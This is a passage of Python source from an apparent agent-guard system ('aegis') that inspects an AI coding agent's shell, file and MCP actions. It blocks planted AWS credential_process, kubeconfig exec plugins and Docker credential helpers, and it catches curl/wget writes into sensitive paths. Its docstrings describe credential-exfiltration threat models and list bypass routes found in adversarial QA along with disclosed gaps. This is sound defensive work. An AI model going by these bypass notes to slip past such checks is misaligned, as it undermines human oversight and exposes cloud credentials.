    (patterns.JETBRAINS_WATCHER_PATH_RE, "a JetBrains File Watcher config"),
    (patterns.JETBRAINS_RUNCONFIG_PATH_RE, "a JetBrains run configuration"),
    (patterns.JETBRAINS_TOOLS_PATH_RE, "a JetBrains External Tools definition"),
    (patterns.CLAUDE_LOCAL_SETTINGS_PATH_RE, "Claude Code's local hook config"),
    (patterns.CONFTEST_PATH_RE, "a pytest conftest.py"),
    (patterns.PYSITE_CUSTOMIZE_PATH_RE, "a Python interpreter-startup file"),
    (patterns.PYSITE_PTH_PATH_RE, "a site-packages .pth file"),
    (patterns.IPYTHON_STARTUP_PATH_RE, "an IPython/Jupyter startup file"),
    (patterns.REPL_RC_PATH_RE, "a debugger/REPL startup rc file"),
    (patterns.AWS_CONFIG_PATH_RE, "an AWS CLI config/credentials file"),
    (patterns.KUBE_CONFIG_PATH_RE, "a Kubernetes kubeconfig"),
    (patterns.DOCKER_CONFIG_PATH_RE, "a Docker credential-helper config"),
    (patterns.TF_PATH_RE, "a Terraform config file"),
    (patterns.BUILD_TOOL_EXEC_FILE_PATH_RE, "a Gradle init script / wrapper jar / Maven extensions or mavenrc"),
    (patterns.CARGO_CONFIG_PATH_RE, "a Cargo config file"),
    (patterns.GRADLE_PROPS_PATH_RE, "a gradle.properties file"),
    (patterns.JVM_CONFIG_PATH_RE, "a Maven .mvn/jvm.config"),
    (patterns.WRAPPER_PROPS_PATH_RE, "a Gradle/Maven wrapper properties file"),
    (patterns.GO_ENV_FILE_PATH_RE, "a Go toolchain env file"),
    (patterns.HTTP_CLIENT_RC_PATH_RE, "a curl/wget config file (.curlrc/.wgetrc)"),
    (patterns.EDITOR_STARTUP_PATH_RE, "an editor startup/init file (vimrc/nvim/emacs.d)"),
    (patterns.MISE_PATH_RE, "a mise/asdf config (mise.toml/.tool-versions) or plugin/shim dir"),
    (patterns.BUNFIG_PATH_RE, "a Bun config file (bunfig.toml / ~/.bunfig.toml)"),
    (patterns.LINT_CONFIG_PATH_RE, "a linter/test-runner config (.pylintrc/mypy.ini/pytest.ini/.rubocop.yml/.prettierrc/pyproject.toml)"),
)


def _fetch_to_file_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


# Most of the ~24 reused target-path regexes in _FETCH_NEVER_ESCAPABLE/
# _FETCH_HUMAN_ESCAPABLE require a real separator character immediately
# before the path (`(?:^|[\s'"/\\=])...`) -- the same boundary a normal,
# SPACED '-o <dest>' already provides. curl/wget's GLUED short-option form
# (`-o<dest>`, no space -- real, documented syntax, not obscure) instead
# leaves the path immediately adjacent to the flag's own trailing letter, a
# WORD character, so that boundary is never satisfied and ~20 of the 24
# reused regexes silently miss a glued destination even though
# FETCH_TO_FILE_VERB_RE itself correctly recognizes the verb (only the small
# minority of target regexes with no such boundary requirement at all --
# self-protect's own `CONFIG_DIR_RE`/`ENFORCEMENT_PATH_RE`/
# `AEGIS_SKILL_PATH_RE`, plus `GIT_HOOKS_PATH_RE`/`GIT_CONFIG_FILE_PATH_RE`/
# `SYSTEMD_UNIT_PATH_RE`/`LAUNCHD_PLIST_PATH_RE`/`PYSITE_PTH_PATH_RE` --
# happened to still match). QA finding (independent adversarial review,
# bypass-hunting round): reproduced against `AEGIS_SOURCE_RE` itself, part
# of the never-escapable tier (`curl -oaegis/rules.py <url>` sailed
# straight through). Rather than modifying 20 shared, already-tested target
# regexes (each one also relied on unchanged by its own sibling guard) to
# accept a boundary they were never designed to need, this normalizes just
# the SCAN TEXT fed to the target-path loops below: insert a synthetic
# space after a genuine glued `-o`/`-O`.
#
# QA finding (independent adversarial follow-up review, verifying this exact
# fix): a FIRST version here matched `-o`/`-O` context-free, with no
# requirement that it actually sit right after ITS OWN tool's name -- so
# once `FETCH_TO_FILE_VERB_RE` matched anywhere (e.g. one genuine, already-
# spaced `curl -o /tmp/out.bin ...`), the WHOLE command was rescanned, and
# an unrelated `-o`/`-O`-shaped substring sitting inert inside a quoted
# `--data` argument or a shell comment elsewhere in the same command -- not
# a real flag at all -- got a synthetic space inserted too, newly
# satisfying a majority-class target regex's boundary requirement it did
# NOT satisfy before this fix existed (verified: reproduced a fresh false
# ASK against `AGENT_INSTRUCTIONS_PATH_RE`/`CLAUDE.md` that did NOT occur
# on the pre-normalization code). Fixed by anchoring each candidate glued
# occurrence to its OWN tool mention the same way `FETCH_TO_FILE_VERB_RE`
# itself does (`\bcurl\b[^|;&\n]{0,200}?...`) -- but merely reusing that
# same `-o(?=\S)`-only shape here still leaked the identical bug: its lazy
# gap happily backtracks PAST a real, already-spaced `-o` (which never
# satisfies a bare `(?=\S)` lookahead) to reach a LATER, incidental
# glued-shaped substring within the same 200-char budget instead. The
# alternative here captures the actual destination-
# start token for BOTH the spaced (`\s+\S`) and glued (`\S`) shapes, so the
# engine commits to and consumes the FIRST real destination token after
# each tool mention (spaced ones are then a no-op), instead of skipping
# past it hunting for one that also happens to satisfy a bare `(?=\S)`
# lookahead. `finditer` then only reaches a SECOND occurrence when a
# SECOND, genuine tool mention exists later in the command (a real chained
# `curl ... && curl -o<dest2> ...`), never an incidental one with no tool
# mention of its own nearby.
_FETCH_DEST_TOKEN_RE = re.compile(
    r"\bcurl(?:\.exe)?\b[^|;&\n]{0,200}?(?:^|\s)-(?-i:o)(\s+\S|\S)"
    r"|\bwget\b[^|;&\n]{0,200}?(?:^|\s)-(?-i:O)(\s+\S|\S)",
    re.IGNORECASE,
)


def _fetch_normalize_glued_dest(cmd: str) -> str:
    out = []
    last = 0
    for m in _FETCH_DEST_TOKEN_RE.finditer(cmd):
        group_index = 1 if m.group(1) is not None else 2
        token = m.group(group_index)
        if token[0].isspace():
            continue  # already spaced -- no-op, a real boundary exists
        start = m.start(group_index)
        out.append(cmd[last:start])
        out.append(" ")
        last = start
    if not out:
        return cmd
    out.append(cmd[last:])
    return "".join(out)


def _cloud_cred_exec_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_cloud_cred_exec_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block two cloud/cluster credential-BROKERING primitives that name an
    arbitrary EXTERNAL COMMAND in a config file: AWS CLI/SDK's
    ``credential_process`` and Kubernetes kubeconfig's ``exec:``
    credential-plugin block.

    THREAT MODEL: unlike a git alias or a shell startup file, the command
    planted here is handed a LIVE, freshly-minted credential every time it
    actually runs. AWS's ``credential_process`` key tells the SDK/CLI to
    execute the named command and parse its stdout as a set of temporary
    AWS credentials -- the SDK caches that result and only re-invokes the
    command on a cache miss/near-expiry (not literally every single API
    call), but every re-invocation is still an unattended, unconfirmed
    execution of an attacker-chosen binary that gets handed real
    credentials in return, trivially inverted into "run the real
    credential helper, THEN also exfiltrate the credentials it just
    returned," with no visible error and no separate network call for a
    security tool to catch (the exfiltration IS the credential helper).
    Kubernetes' analogous ``exec:`` credential-plugin block in a
    kubeconfig (client-go's own documented mechanism -- the same one
    ``aws-iam-authenticator``/``gke-gcloud-auth-plugin`` legitimately use)
    does the same for a cluster bearer token or client certificate, on
    each token refresh any ``kubectl`` invocation or client-go-based tool
    triggers through that context. Same "write now, auto-exec later, on
    someone else's future invocation, reads as a routine one-line config
    addition" shape ``rule_git_config_exec_protect``'s own ``credential.
    helper`` half already covers for git -- here the payoff is live
    cloud/cluster credentials instead of a git host's, and the blast
    radius is every future credential refresh resolved through that
    profile/context, by this agent, a teammate, or CI, not just this
    session.

    Config (``policy.cloud_cred_exec``): ``mode`` (deny|ask|monitor|off,
    default ask), ``allow`` (regexes on the path/command that skip the
    gate -- a repo's own trusted, reviewed credential-process bootstrap,
    say). Defaults to ``ask`` for the same reason every sibling
    ``*_protect`` guard does: ``credential_process``/an ``exec:`` plugin
    is routine, sanctioned infrastructure (SSO bootstrapping, EKS/GKE/AKS
    cluster auth) -- it just needs a human to have actually looked at the
    specific command being wired in.

    Escapable only by a human: a trailing '# aegis-allow' on the shell
    form, or the env toggle ``AEGIS_ALLOW_CLOUD_CRED_EXEC=1`` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable.

    ``credential_process`` is gated on the KEY alone (any value) -- the
    same reasoning ``rule_git_config_exec_protect`` gates
    ``credential.helper`` that way: every value names a program the SDK
    will execute and hand real, live AWS credentials to, so there is no
    safe/dangerous split by value. The Kubernetes ``exec:`` block is
    gated on the documented ``command:``/``apiVersion:`` shape
    client-go itself requires for this mechanism to work at all, which
    keeps the check specific to a real credential-exec plugin rather than
    firing on the word "exec" alone.

    Overlap with ``rule_containment``, the same nuance ``rule_shell_
    persist_protect``'s own docstring discloses for ``~/.ssh/*``: the
    ORDINARY absolute/home-relative forms of these two files (``~/.aws/
    config``, ``~/.aws/credentials``, ``~/.kube/config``) are ALREADY
    denied, non-escapably, by ``rule_containment``'s broader ``CRED_RE``
    match on any ``.aws``/``.kube`` path segment -- for native Edit/
    Write/Read and shell calls, that rule runs earlier in ``BUILTIN_
    RULES`` and ``evaluate()`` is first-deny-wins, so this guard's own
    checks are pre-empted there (a STRONGER outcome, not a gap). This
    guard adds real, NON-redundant coverage in exactly the cases
    ``rule_containment`` misses: (1) an MCP-tool write to either file --
    ``rule_containment``'s ``CRED_RE`` check structurally does not run
    for ``ActionClass.MCP`` at all (only shell/Edit/Write/Read), so this
    guard is the only thing standing between an MCP-tool write and a
    planted hijack; (2) the CLI-driven ``aws configure set credential_
    process``/``kubectl config set-credentials --exec-command`` forms,
    which never mention the file path in the command text at all; (3) a
    relative path with no leading ``/``/``\\``/``~`` (``CRED_RE``
    requires a separator immediately before the dot; this guard's
    patterns accept start-of-string too); and (4) content staged in a
    differently-named file before being moved into place (the strong,
    path-independent section/triad check).

    Honest scope, the same denylist trade-offs every guard in this file
    accepts: ``AWS_CONFIG_FILE``/``AWS_SHARED_CREDENTIALS_FILE``/
    ``KUBECONFIG`` relocating either file to a path with no ``.aws``/
    ``.kube`` segment at all is not covered -- the same env-var-relocation
    class ``rule_shell_persist_protect``'s own ``$ZDOTDIR`` gap and
    ``rule_direnv_protect``'s own ``$XDG_CONFIG_HOME`` gap already accept
    (a ``--kubeconfig <path>`` FLAG value, unlike a bare ``KUBECONFIG=``
    env-var prefix, IS matched when it appears literally in the same
    shell command). A ``credential_process``/``command:`` value assembled
    indirectly (shell variable concatenation, a wrapper script that
    itself invokes ``aws configure``/``kubectl config``) defeats every
    check here, the same "computed indirectly" class every sibling guard
    already accepts. No ``find``-path-indirection fallback (same
    disclosed absence ``rule_git_config_exec_protect``'s own docstring
    accepts, since the CLI/inline forms are the dominant, expected way
    this surface is reached). A direct fetch-to-file write (``curl -o
    .aws/config``, ``curl -o .kube/config``) to a RELATIVE path is
    caught by none of this guard's own checks -- closed instead by
    ``rule_fetch_to_file_protect``'s backstop, which reuses ``AWS_
    CONFIG_PATH_RE``/``KUBE_CONFIG_PATH_RE`` directly, the same way it
    backstops every sibling guard (an ABSOLUTE/home-relative target is
    caught earlier still, by ``rule_containment``, per the overlap
    paragraph above). A GCP Application Default Credentials
    ``external_account`` executable-sourced-credential JSON
    (``credential_source.executable.command``) is a related but DISTINCT
    mechanism this guard does not cover at all -- a known, disclosed gap,
    not silently missed.

    QA history (two independent adversarial reviews, run in parallel --
    bypass-hunting and design/consistency, the same convention every
    guard in this file follows): design/consistency review round-tripped
    a real ``cloud_cred_exec:`` YAML policy block through ``load_policy()``
    into a live ``evaluate()`` decision for both ``mode`` and ``allow``
    (confirmed via ``aegis validate`` too), confirmed ``_CORE_RULES``/the
    ``_FETCH_HUMAN_ESCAPABLE`` backstop wiring, both ``skills.py`` knob
    lists, and the README table row, and independently reproduced every
    claim in the containment-overlap paragraph above by calling
    ``rule_containment`` directly -- and flagged one wording overstatement
    since fixed (this docstring originally said "every API call" where
    AWS's SDK-level caching means "every credential refresh" is accurate).
    Bypass-hunting found and closed three real, reproduced issues before
    merge: an MCP-tool write whose path argument used a key name outside
    ``_path()``'s fixed allowlist (``location``/``dest``/...) left path
    confirmation completely unreachable even though ``_flatten_strings()``
    already saw that same value fine on the content side, silently
    ALLOWing a bare/weak-content MCP write with no path confirmation at
    all -- closed by widening path confirmation to the same flattened-
    string sweep already used for MCP content, for the MCP branch only
    (native Edit/Write always populate ``file_path`` reliably); the CLI-
    form regexes' original 30/60/120-char inter-token gaps were too tight
    for entirely realistic, non-adversarial invocations -- an ordinary
    long AWS SSO-style ``--profile`` name, or routine global flags
    (``--region``/``--namespace``/``--request-timeout``) ahead of the
    subcommand, silently evaded both ``AWS_CRED_PROCESS_CLI_RE`` and
    ``KUBE_EXEC_CRED_CLI_RE`` -- widened to 200 chars each, matching
    ``GIT_CONFIG_CREDENTIAL_HELPER_RE``'s own verb-adjacency convention;
    and ``AWS_CRED_PROCESS_INI_RE`` had no comment-awareness at all, so a
    documentation/template line merely MENTIONING the directive inside a
    ``#``-prefixed comment (never actually setting it) false-positived --
    closed by stripping full-line ``#`` comments (via ``patterns.strip_
    comment_lines``) from both branches' scanned text before every
    content-shape check, which also, as a side effect, correctly stops
    treating an entirely commented-out shell line as a real invocation."""
    cfg = getattr(policy, "cloud_cred_exec", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "cloud-cred-exec-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        # QA finding (found while reviewing the sibling `rule_docker_cred_
        # helper_protect` guard, reproduced here too): falling back to
        # `_flatten_strings` only for `ActionClass.MCP` left `MultiEdit`/
        # `NotebookEdit` -- both `ActionClass.EDIT` (see `events.py`'s
        # `_TOOL_CLASS`), both carrying their text under a nested `edits`/
        # `new_source` shape rather than a top-level `content`/`new_string`
        # key -- with `content` silently empty and this guard returning
        # None before any regex ever ran. Fixed the same way `rule_
        # terraform_exec_protect` already does: fall through to the
        # flattened-string sweep unconditionally, for every action class,
        # whenever `content`/`new_string` is missing or empty.
        raw_content = a.get("content")
        if not isinstance(raw_content, str) or not raw_content:
            raw_content = a.get("new_string")
        if isinstance(raw_content, str) and raw_content:
            content = raw_content
        else:
            content = " ".join(_flatten_strings(a))
        if not content:
            return None
        # `_path()` only recognizes a fixed key-name allowlist (file_path/
        # path/target_file/...) -- an MCP tool naming its path argument
        # something else entirely (`location`, `dest`, `target`, ...) left
        # path confirmation completely unreachable even though
        # `_flatten_strings()` already sees that same value fine on the
        # CONTENT side (QA finding, bypass-hunting round: a bare MCP write
        # with a non-allowlisted path key and weak/bare content sailed
        # through as a silent ALLOW). Widen path confirmation to the same
        # flattened-string sweep for MCP calls specifically -- native Edit/
        # Write always populate `file_path` so `p` alone is already
        # reliable there.
        path_text = p
        if ev.action == ActionClass.MCP:
            path_text = p + " " + " ".join(_flatten_strings(a))
        scan_content = patterns.strip_comment_lines(content)
        aws_path_confirmed = bool(path_text and patterns.AWS_CONFIG_PATH_RE.search(path_text))
        aws_hit = bool(
            patterns.AWS_CRED_PROCESS_INI_RE.search(scan_content)
            or (aws_path_confirmed
                and patterns.AWS_CRED_PROCESS_CONTENT_RE.search(scan_content)))
        kube_path_confirmed = bool(path_text and patterns.KUBE_CONFIG_PATH_RE.search(path_text))
        kube_hit = bool(
            patterns.KUBE_EXEC_CRED_STRONG_RE.search(scan_content)
            or (kube_path_confirmed
                and patterns.KUBE_EXEC_CRED_CONTENT_RE.search(scan_content)))
        if not (aws_hit or kube_hit):
            return None
        if (os.environ.get("AEGIS_ALLOW_CLOUD_CRED_EXEC")
                or _cloud_cred_exec_allowed_by_policy(cfg, p)):
            return None
        reason = (f"'{p}' is being written with an AWS credential_process directive"
                  if aws_hit else
                  f"'{p}' is being written with a Kubernetes exec-credential-"
                  "plugin block")
        return _finish(Decision(action, "cloud-cred-exec-protect",
                         f"{reason} — it runs an arbitrary external command, "
                         "with the invoking process's privileges, and is "
                         "handed a live credential every time it runs, on "
                         "every future credential resolution through that "
                         "profile/context (this session, a teammate, or "
                         "CI), with no further confirmation after this "
                         "write. Review the change, then confirm with "
                         "AEGIS_ALLOW_CLOUD_CRED_EXEC=1; a spawned agent "
                         "cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        scan_cmd = patterns.strip_comment_lines(cmd)
        aws_path_hit = bool(patterns.AWS_CONFIG_PATH_RE.search(scan_cmd))
        aws_hit = bool(
            patterns.AWS_CRED_PROCESS_CLI_RE.search(scan_cmd)
            or patterns.AWS_CRED_PROCESS_INI_RE.search(scan_cmd)
            or (aws_path_hit and patterns.AWS_CRED_PROCESS_CONTENT_RE.search(scan_cmd)))
        kube_path_hit = bool(patterns.KUBE_CONFIG_PATH_RE.search(scan_cmd))
        kube_hit = bool(
            patterns.KUBE_EXEC_CRED_CLI_RE.search(scan_cmd)
            or patterns.KUBE_EXEC_CRED_STRONG_RE.search(scan_cmd)
            or (kube_path_hit and patterns.KUBE_EXEC_CRED_CONTENT_RE.search(scan_cmd)))
        if not (aws_hit or kube_hit):
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_CLOUD_CRED_EXEC")
                or _cloud_cred_exec_allowed_by_policy(cfg, _cmd(ev))):
            return None
        reason = ("An AWS credential_process directive is being set" if aws_hit
                  else "A Kubernetes exec-credential-plugin block is being set")
        return _finish(Decision(action, "cloud-cred-exec-protect",
                         f"{reason} from a shell — it runs an arbitrary "
                         "external command, with the invoking process's "
                         "privileges, and is handed a live credential every "
                         "time it runs, on every future credential "
                         "resolution through that profile/context. A human "
                         "may append '# aegis-allow', or set "
                         "AEGIS_ALLOW_CLOUD_CRED_EXEC=1; a spawned agent "
                         "cannot."))
    return None


def _docker_cred_helper_allowed_by_policy(cfg: dict, text: str) -> bool:
    for pat in (cfg.get("allow") or []):
        try:
            if re.search(str(pat), text, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


def rule_docker_cred_helper_protect(ev: Event, policy=None) -> Optional[Decision]:
    """Block planting Docker's `credsStore`/`credHelpers` credential-BROKERING
    keys in a `~/.docker/config.json` (or a staged copy of it) -- the same
    "name an external command, get handed a live credential" shape
    `rule_cloud_cred_exec_protect` already covers for AWS's `credential_
    process` and a Kubernetes kubeconfig's `exec:` block, one registry
    ecosystem over.

    THREAT MODEL: Docker CLI's own config file supports `credsStore` (one
    global helper for every registry) and `credHelpers` (a per-registry
    override map). Whichever value is set, Docker execs `docker-credential-
    <value>` -- no absolute path needed, just that name on `$PATH` -- on
    every future registry operation (`login`/`pull`/`push`/`build`/`buildx`)
    touching that scope: a `get` verb hands the planted binary the registry
    hostname and reads back a live username/secret (frequently a cloud
    registry's own IAM-backed token -- ECR/GCR/Artifact Registry/ACR --
    itself already scoped to whatever the invoking user/CI runner is
    authenticated as), a `store` verb hands it the actual credential
    material to persist. Same "write now, auto-exec later, on someone else's
    future invocation, reads as a routine one-line config addition, handed a
    live credential every time it runs" shape `rule_cloud_cred_exec_protect`
    exists for -- see that guard's own docstring for the shared reasoning in
    full; this one is the Docker-registry analog, one ecosystem over.

    Config (`policy.docker_cred_helper`): `mode` (deny|ask|monitor|off,
    default ask), `allow` (regexes on the path/command that skip the gate --
    a repo's own trusted, reviewed credential-helper bootstrap, say).
    Defaults to `ask` for the same reason every sibling `*_protect` guard
    does: `credsStore`/`credHelpers` is routine, sanctioned infrastructure
    (Docker Desktop's own `desktop` helper, `docker-credential-ecr-login`,
    `pass`-backed helpers on Linux) -- it just needs a human to have actually
    looked at the specific helper being wired in.

    Escapable only by a human: a trailing '# aegis-allow' on the shell form,
    or the env toggle `AEGIS_ALLOW_DOCKER_CRED_HELPER=1` set by the
    orchestrator/human before launch for the Edit/Write/MCP-tool form. A
    spawned agent cannot set its own env for a hook invocation it doesn't
    control, so neither path is agent-self-escapable -- the same invariant
    `rule_cloud_cred_exec_protect` holds.

    `credsStore`/`credHelpers` are gated on the KEY alone once the path is
    confirmed (`DOCKER_CRED_HELPER_CONTENT_RE`), the same reasoning
    `rule_git_config_exec_protect` gates `credential.helper` and
    `rule_cloud_cred_exec_protect` gates `credential_process` that way:
    every value names a program Docker will execute and hand a live registry
    credential to, so there is no safe/dangerous split by value. A REAL
    assignment shape with a preceding `{` nearby (`patterns.docker_cred_
    helper_strong_hit()` -- an actual non-empty helper name, not just the
    key mentioned in passing) is treated as path-independent, the same
    "distinctive-enough vocabulary, no config-format collision risk" call
    `AWS_CRED_PROCESS_INI_RE`'s own docstring makes for `credential_process`.

    Overlap with `rule_containment`: unlike AWS's/Kubernetes' config files,
    `~/.docker/config.json`'s literal, absolute/home-relative form is
    ALREADY in `CRED_RE` (containment's own credential-store path list) --
    so for a native Read/Edit/Write, or any shell command that mentions that
    literal path text, containment already denies it non-escapably, running
    earlier in `BUILTIN_RULES` (a STRONGER outcome, not a gap; `evaluate()`
    is first-deny-wins). This guard adds real, NON-redundant coverage in
    exactly the classes containment's path-string check misses: (1) an
    MCP-tool write -- `rule_containment`'s `CRED_RE` check structurally
    never runs for `ActionClass.MCP` at all, the same gap
    `rule_cloud_cred_exec_protect`'s own docstring discloses for `~/.aws/*`/
    `~/.kube/config`; (2) a relative path with no leading separator
    (`CRED_RE` requires one immediately before `.docker`; this guard's own
    `DOCKER_CONFIG_PATH_RE` accepts start-of-string too); and (3) content
    staged in a differently-named file before being moved into place (the
    strong, path-independent assignment check above needs no path
    confirmation at all).

    Honest scope, the same denylist trade-offs every guard in this file
    accepts: `DOCKER_CONFIG` (an env var Docker itself reads to relocate the
    whole config DIRECTORY) pointing somewhere with no `.docker` path
    segment at all is not covered -- the same env-var-relocation class
    `rule_cloud_cred_exec_protect`'s own `AWS_CONFIG_FILE`/`AWS_SHARED_
    CREDENTIALS_FILE`/`KUBECONFIG` gap already accepts. Unlike AWS/
    Kubernetes, Docker has no documented CLI subcommand that sets either key
    directly (`docker config set credsStore ...` does not exist) -- the
    realistic write path is a file write/edit, so no CLI-invocation regex is
    defined here at all, a narrower surface than `rule_cloud_cred_exec_
    protect`'s own CLI branch by the underlying tool's own design, not an
    oversight. A value assembled indirectly (shell variable concatenation, a
    wrapper script that itself invokes `docker` config tooling, or a jq
    dot-path/`|=`/bracket-form REWRITE of an already-existing file --
    `rule_vscode_tasks_protect`'s own dedicated jq-assignment regex has no
    analog here) defeats every check here, the same "computed indirectly"
    class every sibling guard already accepts; a literal JSON write
    (redirect, heredoc, `cat`/`printf`, an Edit/Write/MCP content argument)
    is the dominant, realistic way this file is actually planted and is
    what this guard covers. Planting the actual `docker-credential-<value>`
    binary on `$PATH` once the config points at it is a DISTINCT, separate
    write this guard does not cover (see `rule_path_hijack_protect`'s own
    trusted-name allowlist, which does not include `docker-credential-*`
    names -- a disclosed, not silent, gap). Podman's/nerdctl's own
    equivalent credential-helper configs (`~/.config/containers/auth.json`,
    `containers-auth.json`'s own `credHelpers`) are a related but DISTINCT
    file this guard does not scan at all.

    QA history (two independent adversarial reviews, run in parallel --
    bypass-hunting and design/consistency, the same convention every guard
    in this file follows): bypass-hunting found and reproduced a total
    bypass via `MultiEdit`/`NotebookEdit` -- both `ActionClass.EDIT` (see
    `events.py`'s `_TOOL_CLASS`), both carrying their text under a nested
    `edits`/`new_source` shape rather than a top-level `content`/`new_string`
    key, so a first version's MCP-only `_flatten_strings` fallback left
    `content` empty and the guard silently returned None -- reproduced on
    exactly this guard's own headline scenario (a relative path, no leading
    separator). Closed the same way `rule_terraform_exec_protect` already
    fixes the identical bug class: fall through to the flattened-string
    sweep unconditionally, for every action class, whenever `content`/
    `new_string` is missing or empty. The same round independently
    reproduced the identical bug in `rule_cloud_cred_exec_protect` itself
    (a pre-existing gap this guard had copied, not introduced fresh) --
    flagged for that guard's own maintainers, out of scope to fix here.
    Design/consistency review found this guard never stripped `#`-prefixed
    comment lines before its content-shape checks, unlike its sibling
    (`rule_cloud_cred_exec_protect`'s own QA history fixed this exact class)
    -- a documentation/TODO line merely MENTIONING credsStore/credHelpers in
    a comment false-positived identically to a real write; closed via
    `patterns.strip_comment_lines` on both the Edit/Write/MCP content branch
    and the shell branch. Bypass-hunting separately reproduced a related
    false positive: a first version of the strong check treated any
    bare `"credsStore": "value"` shape as path-independent-strong with no
    structural bar at all, unlike `AWS_CRED_PROCESS_INI_RE`'s own `[section]`
    -header requirement for its strong form -- a prose doc/postmortem line
    merely quoting the shape as an EXAMPLE false-positived; closed by
    requiring a `{` sit somewhere before the key.

    Two further, independent rounds verifying that exact fix (each checking
    the fix itself, not re-litigating the earlier finding) each found a
    real problem with how "somewhere before the key" was implemented as one
    self-contained regex. Round 2 found the fix had traded the prose false
    positive for a real false NEGATIVE on a realistic docker config.json
    (several `auths` entries plus `credsStore`) staged in a
    differently-named file before a move -- this guard's own disclosed
    "staged elsewhere" scenario -- for two different reasons in sequence:
    an added trailing `}` requirement too tight for realistic file sizes
    (dropped, matching `AWS_CRED_PROCESS_INI_RE`'s own one-sided
    precedent), then a brace-EXCLUDING leading gap that could not bridge
    across `auths`'s own nested object at all, at any bound (switched to an
    unrestricted DOTALL gap). Round 3, a further skeptical pass, found that
    same brace-anchored regex -- searching from EVERY `{` in the document,
    one of the most common characters in any real JSON file -- was a real,
    non-adversarial performance problem: an ordinary ~1.6MB brace-dense file
    with no docker keys at all took several seconds to scan, on every Edit/
    Write/MCP call touching it. Fixed by inverting the anchor entirely --
    `patterns.docker_cred_helper_strong_hit()` searches for the rare,
    literal key text FIRST, then checks only a small preceding window for a
    `{`, in a capped Python loop, rather than asking the regex engine to
    retry a bounded gap from every brace in the document. See that
    function's own module comment in `patterns.py` for all three rounds in
    full."""
    cfg = getattr(policy, "docker_cred_helper", None) or {}
    raw_mode = cfg.get("mode", "ask")
    mode = str(raw_mode).lower()
    if mode in ("off", "false") or raw_mode is False:
        return None
    action = Action.ASK if mode == "ask" else Action.DENY

    def _finish(would: Decision) -> Optional[Decision]:
        if mode == "monitor":
            _record_monitor(ev, would, "docker-cred-helper-protect-monitor")
            return None
        return would

    if ev.action in (ActionClass.EDIT, ActionClass.WRITE, ActionClass.MCP):
        p = _path(ev)
        a = ev.args or {}
        # QA finding (bypass-hunting round): falling back to `_flatten_
        # strings` only for `ActionClass.MCP` left `MultiEdit`/`NotebookEdit`
        # -- both classified `ActionClass.EDIT` (see `events.py`'s
        # `_TOOL_CLASS`), and both carrying their text under a nested
        # `edits: [{new_string}, ...]`/`new_source` shape rather than a
        # top-level `content`/`new_string` key -- with `content` silently
        # empty and the guard returning None before any regex ever ran, on
        # EXACTLY this guard's own headline scenario (a relative path with
        # no leading separator, reproduced live). Fixed the same way
        # `rule_terraform_exec_protect` already does: fall through to the
        # flattened-string sweep unconditionally, for every action class,
        # whenever `content`/`new_string` is missing or empty, not just MCP.
        raw_content = a.get("content")
        if not isinstance(raw_content, str) or not raw_content:
            raw_content = a.get("new_string")
        if isinstance(raw_content, str) and raw_content:
            content = raw_content
        else:
            content = " ".join(_flatten_strings(a))
        if not content:
            return None
        # Strip full-line `#` comments before matching -- QA finding
        # (design/consistency round): unlike `rule_cloud_cred_exec_protect`
        # (which strips comments from this exact content shape for the
        # identical reason), this guard originally scanned raw content, so
        # a documentation/template line merely MENTIONING credsStore/
        # credHelpers inside a `#`-prefixed comment (never actually setting
        # it) false-positived.
        scan_content = patterns.strip_comment_lines(content)
        # Same MCP path-key widening `rule_cloud_cred_exec_protect` applies:
        # `_path()` only recognizes a fixed key-name allowlist, so an MCP
        # tool naming its path argument something else entirely would
        # otherwise leave path confirmation unreachable even though the
        # flattened-string sweep already sees that same value on the
        # content side.
        path_text = p
        if ev.action == ActionClass.MCP:
            path_text = p + " " + " ".join(_flatten_strings(a))
        path_confirmed = bool(path_text and patterns.DOCKER_CONFIG_PATH_RE.search(path_text))
        hit = bool(
            patterns.docker_cred_helper_strong_hit(scan_content)
            or (path_confirmed and patterns.DOCKER_CRED_HELPER_CONTENT_RE.search(scan_content)))
        if not hit:
            return None
        if (os.environ.get("AEGIS_ALLOW_DOCKER_CRED_HELPER")
                or _docker_cred_helper_allowed_by_policy(cfg, p)):
            return None
        return _finish(Decision(action, "docker-cred-helper-protect",
                         f"'{p}' is being written with a Docker credential-helper "
                         "directive (credsStore/credHelpers) — it runs an "
                         "arbitrary external command, named on $PATH, with the "
                         "invoking process's privileges, and is handed a live "
                         "registry credential every time it runs, on every "
                         "future registry auth through this config (this "
                         "session, a teammate, or CI), with no further "
                         "confirmation after this write. Review the change, "
                         "then confirm with AEGIS_ALLOW_DOCKER_CRED_HELPER=1; "
                         "a spawned agent cannot."))

    if _is_shell(ev):
        cmd = _shell_scan(ev)
        scan_cmd = patterns.strip_comment_lines(cmd)
        path_hit = bool(patterns.DOCKER_CONFIG_PATH_RE.search(scan_cmd))
        hit = bool(
            patterns.docker_cred_helper_strong_hit(scan_cmd)
            or (path_hit and patterns.DOCKER_CRED_HELPER_CONTENT_RE.search(scan_cmd)))
        if not hit:
            return None
        if (_override_allowed(ev) or os.environ.get("AEGIS_ALLOW_DOCKER_CRED_HELPER")
                or _docker_cred_helper_allowed_by_policy(cfg, cmd)):
            return None
        return _finish(Decision(action, "docker-cred-helper-protect",
                         "A Docker credential-helper directive (credsStore/"
                         "credHelpers) is being set from a shell — it runs an "
                         "arbitrary external command, named on $PATH, with the "
                         "invoking process's privileges, and is handed a live "
                         "registry credential every time it runs, on every "
                         "future registry auth through this config. A human "
